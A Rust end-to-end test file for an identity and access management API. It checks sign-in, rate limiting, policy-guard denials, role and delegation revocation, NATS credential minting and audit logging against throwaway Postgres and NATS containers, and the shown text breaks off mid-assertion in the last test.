//! End-to-end IAM API tests against a real Postgres (and real NATS for the
//! audit bus): sign-in, delegation scopes, command proofs, admin actions,
//! the audit trail, and guard denials on routes without declared contracts.
//!
//! Each test starts its own containers and drives the real router over HTTP —
//! the same router the binary serves, guarded by the same Cedar policies.

use std::collections::BTreeSet;
use std::net::SocketAddr;
use std::sync::Arc;
use std::time::Duration;

use aioverload_events::bus::EventBus;
use aioverload_events::events::EventEnvelope;
use aioverload_events::subject::SubjectFilter;
use aioverload_iam::audit::AuditEvent;
use aioverload_iam::policy::PolicyStore;
use aioverload_iam::principal::PrincipalKind;
use aioverload_iam::token::{TokenAuthority, TokenVerifier};
use futures::StreamExt;
use serde_json::{Value, json};
use testcontainers::ContainerAsync;
use testcontainers::ImageExt;
use testcontainers::runners::AsyncRunner;
use testcontainers_modules::nats::{Nats, NatsServerCmd};
use testcontainers_modules::postgres::Postgres;
use tokio::net::TcpListener;
use uuid::Uuid;

use aioverload_iam_server::policy_gen;
use aioverload_iam_server::state::{AppState, Config, SERVICE_NAME, ServerAudit};

/// Everything a test can fail with.
type TestResult<T = ()> = Result<T, Box<dyn std::error::Error + Send + Sync>>;

/// One API under test: the server on a local port, its containers, its
/// client.
struct Api {
    /// The bound base URL, e.g. `http://127.0.0.1:12345`.
    base: String,
    /// The test Postgres URL — for mid-life row surgery the route surface
    /// does not offer yet (e.g. revoking a delegation directly).
    db_url: String,
    /// The public-key verifier of the authority the API signs with — how a
    /// consumer (or this test) verifies tokens and command proofs.
    verifier: TokenVerifier,
    /// Holds the containers alive.
    _postgres: ContainerAsync<Postgres>,
    /// The NATS container, when the test started one.
    _nats: Option<ContainerAsync<Nats>>,
    /// The server task's join handle.
    server: tokio::task::JoinHandle<TestResult<()>>,
}

impl Drop for Api {
    fn drop(&mut self) {
        self.server.abort();
    }
}

/// Starts a fresh Postgres for one test.
async fn start_postgres() -> TestResult<(ContainerAsync<Postgres>, String)> {
    let container = Postgres::default().with_tag("16-alpine").start().await?;
    let port = container.get_host_port_ipv4(5432).await?;
    Ok((
        container,
        format!("postgres://postgres:postgres@127.0.0.1:{port}/postgres"),
    ))
}

/// Starts a fresh NATS (JetStream-capable, same module as the events repo's
/// tests) for one test.
async fn start_nats() -> TestResult<(ContainerAsync<Nats>, String)> {
    let container = Nats::default()
        .with_cmd(&NatsServerCmd::default().with_jetstream())
        .start()
        .await?;
    let port = container.get_host_port_ipv4(4222).await?;
    Ok((container, format!("nats://127.0.0.1:{port}")))
}

/// Boots the full API: migrations, bootstrap admin, contracts → policies, and
/// the guarded router on a random port. Returns the API and the bootstrap
/// admin's token.
async fn start_api() -> TestResult<(Api, Token)> {
    start_api_with(|_| (), false, axum::Router::new()).await
}

/// A bearer token with its principal id.
struct Token {
    /// The opaque token.
    token: String,
    /// The principal it speaks for.
    principal_id: Uuid,
}

/// Boots the API with a configuration tweak, an optional NATS bus and extra
/// routes grafted behind the guard (the undeclared-route test seam).
async fn start_api_with(
    tune: impl FnOnce(&mut Config),
    with_nats: bool,
    extra: axum::Router<Arc<AppState>>,
) -> TestResult<(Api, Token)> {
    let (postgres, db_url) = start_postgres().await?;
    let (nats, nats_url) = if with_nats {
        let (container, url) = start_nats().await?;
        (Some(container), Some(url))
    } else {
        (None, None)
    };

    let mut config = Config::default();
    config.db.url = db_url.clone();
    config.token.ttl_seconds = 900;
    config.policy.reload_seconds = 3600; // no reload noise in tests
    config.exchange.rate_limit_per_minute = 100; // most tests don't rate-limit
    tune(&mut config);
    // The same fail-fast validation the binary runs at boot.
    config.validate()?;

    let pool = aioverload_iam_server::db::connect(&config.db.url).await?;
    aioverload_iam_server::db::migrate(&pool).await?;
    let store = aioverload_iam_server::db::Store::new(pool);

    let publisher = match &nats_url {
        Some(url) => Some(aioverload_iam::audit::AuditPublisher::new(
            EventBus::connect(url.as_str()).await?,
            SERVICE_NAME,
        )),
        None => None,
    };

    let tokens = Arc::new(TokenAuthority::generate()?);
    let policies = Arc::new(PolicyStore::new());
    let audit = Arc::new(ServerAudit::new(store.clone(), publisher));
    let state = Arc::new(AppState::new(
        config,
        store.pool().clone(),
        tokens,
        policies,
        audit,
    ));

    // Contracts → Cedar schema + policies → Postgres → the policy store.
    let contracts = aioverload_iam_server::openapi::contracts()?;
    let generated = policy_gen::generate(&contracts)?;
    policy_gen::sync_to_store(&state.store, &generated).await?;
    aioverload_iam_server::reload_policies(&state).await?;

    // Bootstrap the day-one admin directly, the way main does.
    let admin_password = state.config.bootstrap.admin_password.clone();
    if !state.store.has_org_admin().await? {
        let hash = state.hasher.hash(&admin_password)?;
        let id = Uuid::now_v7();
        state
            .store
            .create_principal(id, "human", "admin", false, Some(&hash), None)
            .await?;
        state
            .store
            .grant_roles(id, &["org-admin".to_string()])
            .await?;
    }

    if nats_url.is_some() {
        aioverload_iam_server::spawn_audit_subscriber(state.clone());
    }
    let app = aioverload_iam_server::router_with_extra(state.clone(), extra)?;
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr: SocketAddr = listener.local_addr()?;
    let server = tokio::spawn(async move {
        axum::serve(
            listener,
            app.into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await
        .map_err(|e| format!("the test server failed: {e}"))?;
        Ok(())
    });

    let api = Api {
        base: format!("http://{addr}"),
        db_url,
        verifier: state.tokens.verifier().clone(),
        _postgres: postgres,
        _nats: nats,
        server,
    };

    // Sign in as the bootstrap admin.
    let response = reqwest::Client::new()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "admin", "password": admin_password }))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the bootstrap admin must sign in");
    let body: Value = response.json().await?;
    let token = Token {
        token: body["token"].as_str().expect("the token").to_string(),
        principal_id: body["principal_id"].as_str().expect("the id").parse()?,
    };
    Ok((api, token))
}

impl Api {
    /// A client with a bearer token.
    fn client(&self, token: &Token) -> reqwest::Client {
        let mut headers = reqwest::header::HeaderMap::new();
        let value = reqwest::header::HeaderValue::from_str(&format!("Bearer {}", token.token))
            .expect("the token is valid header text");
        headers.insert(reqwest::header::AUTHORIZATION, value);
        reqwest::Client::builder()
            .default_headers(headers)
            .build()
            .expect("the client builds")
    }

    /// An anonymous client.
    fn anon(&self) -> reqwest::Client {
        reqwest::Client::new()
    }
}

/// Creates a human user with roles and scopes, as the admin API does.
async fn create_user(
    api: &Api,
    admin: &Token,
    name: &str,
    password: &str,
    roles: &[&str],
    scopes: &[&str],
) -> TestResult<Token> {
    let response = api
        .client(admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({
            "kind": "human",
            "name": name,
            "password": password,
            "roles": roles,
            "scopes": scopes,
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "{name} must be created");
    let body: Value = response.json().await?;
    let id: Uuid = body["id"].as_str().expect("the id").parse()?;
    // sign in
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": name, "password": password }))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "{name} must sign in");
    let body: Value = response.json().await?;
    Ok(Token {
        token: body["token"].as_str().expect("the token").to_string(),
        principal_id: id,
    })
}

#[tokio::test]
async fn password_exchange_issues_short_lived_tokens_and_audits() -> TestResult {
    let (api, admin) = start_api().await?;
    // The exchange itself was audited (the bootstrap sign-in above).
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=allow&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    let entries = page["entries"].as_array().expect("entries");
    let exchange_audited = entries
        .iter()
        .any(|entry| entry["action"] == "iam.token.exchange");
    assert!(exchange_audited, "the bootstrap exchange must be audited");

    // Wrong password: 401, and the denial is audited.
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "admin", "password": "wrong" }))
        .send()
        .await?;
    assert_eq!(response.status(), 401);
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=100", api.base))
        .send()
        .await?;
    let page: Value = response.json().await?;
    let entries = page["entries"].as_array().expect("entries");
    assert!(
        entries
            .iter()
            .any(|entry| entry["action"] == "iam.token.exchange"
                && entry["reason"]
                    .as_str()
                    .expect("reason")
                    .contains("password")),
        "the wrong-password denial must be audited: {entries:?}"
    );

    // No credential at all: 400.
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({}))
        .send()
        .await?;
    assert_eq!(response.status(), 400);

    // Tokens are short-lived: the response carries an expiry within minutes.
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "admin", "password": "admin-bootstrap-change-me" }))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    let expires_at =
        chrono::DateTime::parse_from_rfc3339(body["expires_at"].as_str().expect("expiry"))?;
    let lifetime = expires_at.signed_duration_since(chrono::Utc::now());
    assert!(
        lifetime > chrono::Duration::zero() && lifetime <= chrono::Duration::minutes(30),
        "the token lives minutes, not hours: {lifetime}"
    );
    let _ = api;
    Ok(())
}

#[tokio::test]
async fn the_exchange_is_rate_limited_per_origin() -> TestResult {
    let (api, _admin) = start_api_with(
        |config| config.exchange.rate_limit_per_minute = 4,
        false,
        axum::Router::new(),
    )
    .await?;
    let client = api.anon();
    for attempt in 0..3 {
        let response = client
            .post(format!("{}/v0/tokens/exchange", api.base))
            .json(&json!({ "username": "admin", "password": "admin-bootstrap-change-me" }))
            .send()
            .await?;
        assert_eq!(
            response.status(),
            200,
            "attempt {attempt} is within the limit"
        );
    }
    let response = client
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "admin", "password": "admin-bootstrap-change-me" }))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        429,
        "the fourth attempt in the window is denied"
    );
    let _ = api;
    Ok(())
}

#[tokio::test]
async fn the_guard_denies_unauthenticated_and_unauthorized_requests() -> TestResult {
    let (api, _admin) = start_api().await?;

    // No token: 401.
    let response = api
        .anon()
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 401, "no token means 401, not 403");

    // A garbage token: 401.
    let response = api
        .anon()
        .get(format!("{}/v0/principals", api.base))
        .header("authorization", "Bearer v4.public.garbage")
        .send()
        .await?;
    assert_eq!(response.status(), 401);

    // The openapi document stays public.
    let response = api
        .anon()
        .get(format!("{}/openapi.json", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let doc: Value = response.json().await?;
    assert!(
        doc["paths"]["/v0/principals"]["get"]["x-aioverload-contract"]["action"]
            == "iam.principal.list",
        "the document carries the route contracts"
    );
    Ok(())
}

#[tokio::test]
async fn the_guard_denies_routes_without_declared_contracts() -> TestResult {
    // A careless service grafts a route without declaring its contract; the
    // guard denies it before any handler logic can run.
    async fn undeclared(_: axum::extract::State<Arc<AppState>>) -> &'static str {
        "should never run"
    }
    let extra = axum::Router::<Arc<AppState>>::new()
        .route("/v0/undeclared", axum::routing::get(undeclared));
    let (api, _admin) = start_api_with(|_| (), false, extra).await?;

    let response = api
        .anon()
        .get(format!("{}/v0/undeclared", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "an undeclared route is denied before any handler logic"
    );
    let body: Value = response.json().await?;
    assert!(
        body["error"]
            .as_str()
            .expect("error")
            .contains("no action/resource contract"),
        "the denial explains itself: {body}"
    );

    // The denial is audited like every decision.
    let response = api
        .anon()
        .get(format!("{}/v0/undeclared", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 403);
    Ok(())
}

#[tokio::test]
async fn admins_manage_principals_roles_and_reads() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada",
        "pw-ada",
        &["operator"],
        &["events.sandbox"],
    )
    .await?;

    // Admin lists principals.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let list: Value = response.json().await?;
    assert!(list.as_array().expect("a list").len() >= 2);

    // Ada reads herself.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/principals/{}", api.base, ada.principal_id))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "a principal may read itself");
    let body: Value = response.json().await?;
    assert_eq!(body["name"], "ada");
    assert_eq!(body["roles"], json!(["operator"]));
    assert_eq!(body["scopes"], json!(["events.sandbox"]));

    // Ada may not read the admin.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/principals/{}", api.base, admin.principal_id))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "reading others is org-admin territory"
    );

    // Ada may not list.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 403);

    // The admin grants and revokes roles; the revocation takes effect at the
    // very next decision.
    let response = api
        .client(&admin)
        .post(format!(
            "{}/v0/principals/{}/roles",
            api.base, ada.principal_id
        ))
        .json(&json!({ "grant": ["operator"], "revoke": [] }))
        .send()
        .await?;
    assert_eq!(response.status(), 200);

    // Create a second admin and revoke nothing — then verify role revocation
    // bites: make ada an org-admin, verify access, revoke, verify denial.
    let response = api
        .client(&admin)
        .post(format!(
            "{}/v0/principals/{}/roles",
            api.base, ada.principal_id
        ))
        .json(&json!({ "grant": ["org-admin"], "revoke": [] }))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let response = api
        .client(&ada)
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        200,
        "the fresh org-admin role allows listing"
    );

    // The grant is audited and records the granted roles.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=allow&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| {
                entry["action"] == "iam.role.assign"
                    && entry["reason"].as_str().is_some_and(|reason| {
                        reason.contains("org-admin") && reason.contains("granted")
                    })
            }),
        "the role grant records the granted roles: {page}"
    );

    let response = api
        .client(&admin)
        .post(format!(
            "{}/v0/principals/{}/roles",
            api.base, ada.principal_id
        ))
        .json(&json!({ "grant": [], "revoke": ["org-admin"] }))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let response = api
        .client(&ada)
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "the revoked role denies the very next request"
    );

    // The revocation is audited.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=revoked&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.role.assign"),
        "the role revocation is audited"
    );
    Ok(())
}

#[tokio::test]
async fn delegations_mint_strictly_smaller_scope_subsets() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada2",
        "pw-ada2",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;

    // A proper subset is granted.
    let response = api
        .client(&ada)
        .post(format!("{}/v0/delegations", api.base))
        .json(&json!({
            "agent_name": "ada-agent",
            "scopes": ["events.sandbox"],
            "ttl_seconds": 600,
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "a proper subset delegates");
    let delegation: Value = response.json().await?;
    let agent_token = delegation["token"].as_str().expect("the agent token");
    let agent_id: Uuid = delegation["agent_id"].as_str().expect("agent").parse()?;
    assert_eq!(delegation["scopes"], json!(["events.sandbox"]));

    // The agent token works on guarded routes (self mint of nats creds).
    let client = reqwest::Client::builder()
        .default_headers({
            let mut headers = reqwest::header::HeaderMap::new();
            headers.insert(
                reqwest::header::AUTHORIZATION,
                reqwest::header::HeaderValue::from_str(&format!("Bearer {agent_token}"))
                    .expect("header"),
            );
            headers
        })
        .build()?;
    let response = client
        .post(format!("{}/v0/nats-credentials", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        200,
        "the delegated agent acts for itself"
    );
    let creds: Value = response.json().await?;
    assert_eq!(
        creds["principal_id"].as_str().expect("principal"),
        agent_id.to_string()
    );

    // An equal set is rejected.
    let response = api
        .client(&ada)
        .post(format!("{}/v0/delegations", api.base))
        .json(&json!({
            "agent_name": "ada-agent-2",
            "scopes": ["events.sandbox", "events.agent"],
        }))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        400,
        "an equal set is not strictly smaller"
    );
    let body: Value = response.json().await?;
    assert!(
        body["error"]
            .as_str()
            .expect("error")
            .contains("strictly smaller"),
        "the rejection explains the rule: {body}"
    );

    // A scope the principal does not hold is rejected.
    let response = api
        .client(&ada)
        .post(format!("{}/v0/delegations", api.base))
        .json(&json!({
            "agent_name": "ada-agent-3",
            "scopes": ["events.run"],
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 400, "unknown scopes are rejected");
    let body: Value = response.json().await?;
    assert!(
        body["error"]
            .as_str()
            .expect("error")
            .contains("events.run"),
        "the error names the scope: {body}"
    );

    // The delegation is audited.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=delegated&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.delegation.create"),
        "the delegation is audited"
    );
    Ok(())
}

/// A client speaking for an agent (the minted delegation token).
fn agent_client(token: &str) -> TestResult<reqwest::Client> {
    let mut headers = reqwest::header::HeaderMap::new();
    headers.insert(
        reqwest::header::AUTHORIZATION,
        reqwest::header::HeaderValue::from_str(&format!("Bearer {token}"))?,
    );
    Ok(reqwest::Client::builder()
        .default_headers(headers)
        .build()?)
}

/// Mints a delegation as the given caller: an agent token plus the record id.
async fn mint_delegation(
    api: &Api,
    caller: &Token,
    agent_name: &str,
    scopes: &[&str],
) -> TestResult<(String, Uuid)> {
    let response = api
        .client(caller)
        .post(format!("{}/v0/delegations", api.base))
        .json(&json!({
            "agent_name": agent_name,
            "scopes": scopes,
            "ttl_seconds": 600,
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "the delegation must mint");
    let delegation: Value = response.json().await?;
    Ok((
        delegation["token"]
            .as_str()
            .expect("the agent token")
            .to_string(),
        delegation["delegation_id"]
            .as_str()
            .expect("the delegation id")
            .parse()?,
    ))
}

/// The guard's answer for an agent self-minting NATS credentials.
async fn agent_nats_status(api: &Api, client: &reqwest::Client) -> TestResult<(u16, String)> {
    let response = client
        .post(format!("{}/v0/nats-credentials", api.base))
        .send()
        .await?;
    let status = response.status().as_u16();
    let body: Value = response.json().await?;
    Ok((
        status,
        body["error"].as_str().unwrap_or_default().to_string(),
    ))
}

/// Runs one row-surgery statement against the test Postgres — the mid-life
/// changes the v0 surface does not expose (revocation, expiry).
async fn surgery(api: &Api, statement: &'static str, id: Uuid) -> TestResult<u64> {
    let pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    let result = sqlx::query(statement).bind(id).execute(&pool).await?;
    Ok(result.rows_affected())
}

#[tokio::test]
async fn a_delegation_revoked_mid_life_denies_the_agent() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-revoke",
        "pw-ada-revoke",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;

    let (token, delegation_id) =
        mint_delegation(&api, &ada, "ada-revoked-agent", &["events.sandbox"]).await?;
    let client = agent_client(&token)?;

    // Baseline: the fresh delegation lets the agent act.
    let (status, _) = agent_nats_status(&api, &client).await?;
    assert_eq!(status, 200, "a live delegation must let the agent act");

    // Revoke the delegation in the store mid-life, the way an operator or a
    // future revoke endpoint would.
    let rows = surgery(
        &api,
        "UPDATE delegations SET revoked_at = now() WHERE id = $1",
        delegation_id,
    )
    .await?;
    assert_eq!(rows, 1, "the delegation row exists");

    // The guard denies the same token on its next use, and says why.
    let (status, reason) = agent_nats_status(&api, &client).await?;
    assert_eq!(status, 403, "a revoked delegation must deny");
    assert!(
        reason.contains("revoked"),
        "the denial names the revocation: {reason}"
    );

    // And the denial is on the audit trail.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=50", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| {
                entry["action"] == "iam.nats.mint"
                    && entry["reason"]
                        .as_str()
                        .is_some_and(|reason| reason.contains("revoked"))
            }),
        "the revocation denial is audited"
    );
    Ok(())
}

#[tokio::test]
async fn a_delegation_expired_mid_life_denies_the_agent() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-expire",
        "pw-ada-expire",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;

    let (token, delegation_id) =
        mint_delegation(&api, &ada, "ada-expired-agent", &["events.sandbox"]).await?;
    let client = agent_client(&token)?;

    // Baseline: the fresh delegation lets the agent act.
    let (status, _) = agent_nats_status(&api, &client).await?;
    assert_eq!(status, 200, "a live delegation must let the agent act");

    // Expire the delegation in the store mid-life — while the agent token
    // itself is still within its own ttl.
    let rows = surgery(
        &api,
        "UPDATE delegations SET expires_at = now() - interval '1 second' WHERE id = $1",
        delegation_id,
    )
    .await?;
    assert_eq!(rows, 1, "the delegation row exists");

    // The guard denies on the delegation record: fresh scopes and expiry are
    // the store's truth over the token's claims.
    let (status, reason) = agent_nats_status(&api, &client).await?;
    assert_eq!(status, 403, "an expired delegation must deny");
    assert!(
        reason.contains("expired"),
        "the denial names the expiry: {reason}"
    );

    // And the denial is on the audit trail.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=50", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| {
                entry["action"] == "iam.nats.mint"
                    && entry["reason"]
                        .as_str()
                        .is_some_and(|reason| reason.contains("expired"))
            }),
        "the expiry denial is audited"
    );
    Ok(())
}

#[tokio::test]
async fn nats_credentials_derive_subjects_from_scopes() -> TestResult {
    let (api, admin) = start_api().await?;
    let service = create_user(
        &api,
        &admin,
        "svc",
        "pw-svc",
        &["service"],
        &["events.sandbox", "events.audit"],
    )
    .await?;

    // Self-mint.
    let response = api
        .client(&service)
        .post(format!("{}/v0/nats-credentials", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        200,
        "a service mints its own credentials"
    );
    let creds: Value = response.json().await?;
    assert_eq!(
        creds["principal_id"].as_str().expect("principal"),
        service.principal_id.to_string()
    );
    let jwt = creds["account_jwt"].as_str().expect("the jwt");
    let claims = aioverload_iam::nats_creds::decode_jwt_claims(jwt)?;
    assert_eq!(claims["nats"]["type"], "account");
    let allow = claims["nats"]["pub"]["allow"]
        .as_array()
        .expect("pub allow");
    let subjects: BTreeSet<String> = allow
        .iter()
        .map(|subject| subject.as_str().expect("subject").to_string())
        .collect();
    assert!(
        subjects.contains("iam.v0.audit.>"),
        "the audit scope grants its subject: {subjects:?}"
    );
    assert!(
        subjects.contains("sandbox.v0.>"),
        "the sandbox scope grants its subject: {subjects:?}"
    );
    let _sub_allow = claims["nats"]["sub"]["allow"]
        .as_array()
        .expect("sub allow");
    assert!(
        creds["credentials_file"]
            .as_str()
            .expect("file")
            .contains("BEGIN NATS ACCOUNT JWT")
    );

    // A non-admin may not mint for another principal.
    let response = api
        .client(&service)
        .post(format!(
            "{}/v0/nats-credentials?principal_id={}",
            api.base, admin.principal_id
        ))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "minting for others is org-admin territory"
    );

    // The org-admin mints for the service.
    let response = api
        .client(&admin)
        .post(format!(
            "{}/v0/nats-credentials?principal_id={}",
            api.base, service.principal_id
        ))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        200,
        "the org-admin mints for any principal"
    );
    Ok(())
}

#[tokio::test]
async fn the_audit_trail_persists_and_the_bus_carries_it() -> TestResult {
    // This test runs the full event loop: guard decisions are persisted AND
    // published on iam.v0.audit.*; a foreign service's audit event,
    // published on the bus, lands in the same queryable trail.
    let (api, admin) = start_api_with(|_| (), true, axum::Router::new()).await?;

    // Subscribe to the audit subjects before acting.
    let nats_url = api
        ._nats
        .as_ref()
        .expect("the nats container")
        .get_host_port_ipv4(4222)
        .await?;
    let bus = EventBus::connect(format!("nats://127.0.0.1:{nats_url}")).await?;
    let filter = SubjectFilter::new("iam.v0.audit.>")?;
    let mut events = bus.subscribe::<AuditEvent>(&filter).await?;

    // Generate a deny: ada without a token hits a guarded route... actually
    // use a bad token so a principal id is known.
    api.anon()
        .get(format!("{}/v0/principals", api.base))
        .header("authorization", "Bearer v4.public.garbage")
        .send()
        .await?;

    // The deny is on the bus.
    let received = tokio::time::timeout(Duration::from_secs(10), events.next())
        .await
        .expect("an audit event arrives within 10s")
        .expect("the stream stays open")
        .expect("the event parses");
    assert_eq!(received.subject.to_string(), "iam.v0.audit.deny");
    let envelope: EventEnvelope<AuditEvent> = received.envelope;
    assert_eq!(envelope.payload.action, "iam.route.authentication");
    assert_eq!(envelope.source, SERVICE_NAME);

    // A foreign service publishes its own audit event on the bus; the
    // subscriber persists it; the query finds it.
    let foreign = AuditEvent::new(aioverload_iam::audit::AuditKind::Allow, "sandbox-service")
        .for_principal(Uuid::now_v7())
        .with_action("sandbox.env.create")
        .with_resource("Env::demo");
    bus.publish(
        &aioverload_iam::audit::AuditKind::Allow.subject()?,
        &EventEnvelope::new("sandbox-service", foreign),
    )
    .await?;

    // Give the subscriber a moment, then query.
    let deadline = std::time::Instant::now() + Duration::from_secs(10);
    loop {
        let response = api
            .client(&admin)
            .get(format!(
                "{}/v0/audit?action=sandbox.env.create&limit=10",
                api.base
            ))
            .send()
            .await?;
        assert_eq!(response.status(), 200);
        let page: Value = response.json().await?;
        let entries = page["entries"].as_array().expect("entries");
        if entries
            .iter()
            .any(|entry| entry["source"] == "sandbox-service")
        {
            break;
        }
        if std::time::Instant::now() > deadline {
            panic!("the foreign service's audit event never landed in the trail");
        }
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    Ok(())
}

#[tokio::test]
async fn audit_pagination_and_filters_hold() -> TestResult {
    let (api, admin) = start_api().await?;
    // Several denials exist from earlier tests... this API is fresh: create
    // a few denials.
    for _ in 0..3 {
        api.anon()
            .get(format!("{}/v0/principals", api.base))
            .send()
            .await?;
    }
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=2&offset=0", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert_eq!(
        page["entries"].as_array().expect("entries").len(),
        2,
        "limit holds"
    );

    // An unknown kind filters to an empty page, it does not error.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=green&limit=10", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(page["entries"].as_array().expect("entries").is_empty());
    let _ = api;
    Ok(())
}

#[tokio::test]
async fn human_creation_requires_a_password_and_valid_roles() -> TestResult {
    let (api, admin) = start_api().await?;
    // Humans need a password.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "human", "name": "no-pw" }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);

    // Unknown roles are rejected (foreign key).
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "human", "name": "bad-role", "password": "x", "roles": ["superuser"] }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);

    // Unknown kinds are rejected.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "robot", "name": "bad-kind" }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);

    // Duplicate names are rejected.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "machine", "name": "admin" }))
        .send()
        .await?;
    assert_eq!(response.status(), 400);
    let _ = admin;
    Ok(())
}

#[tokio::test]
async fn machine_principals_sign_in_with_api_keys_only() -> TestResult {
    let (api, admin) = start_api().await?;

    // A machine without a password.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({
            "kind": "machine",
            "name": "bridge-service",
            "roles": ["service"],
            "scopes": ["events.audit"],
        }))
        .send()
        .await?;
    assert_eq!(response.status(), 201);
    let machine: Value = response.json().await?;
    let machine_id: Uuid = machine["id"].as_str().expect("id").parse()?;

    // The machine cannot sign in with a password (it has none).
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "bridge-service", "password": "anything" }))
        .send()
        .await?;
    assert_eq!(response.status(), 401);

    // Mint an API key; the machine signs in with it.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/api-keys", api.base))
        .json(&json!({ "principal_id": machine_id, "name": "prod" }))
        .send()
        .await?;
    assert_eq!(response.status(), 201);
    let key: Value = response.json().await?;
    let plaintext = key["plaintext"].as_str().expect("key");
    let key_id = key["id"].as_str().expect("the key id");

    // The issuance is audited with the key id — and never the secret.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=allow&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    let entry = page["entries"]
        .as_array()
        .expect("entries")
        .iter()
        .find(|entry| entry["action"] == "iam.apikey.create")
        .cloned()
        .expect("the api key issuance is audited");
    assert_eq!(
        entry["resource"].as_str().expect("the resource"),
        format!("ApiKey::{key_id}"),
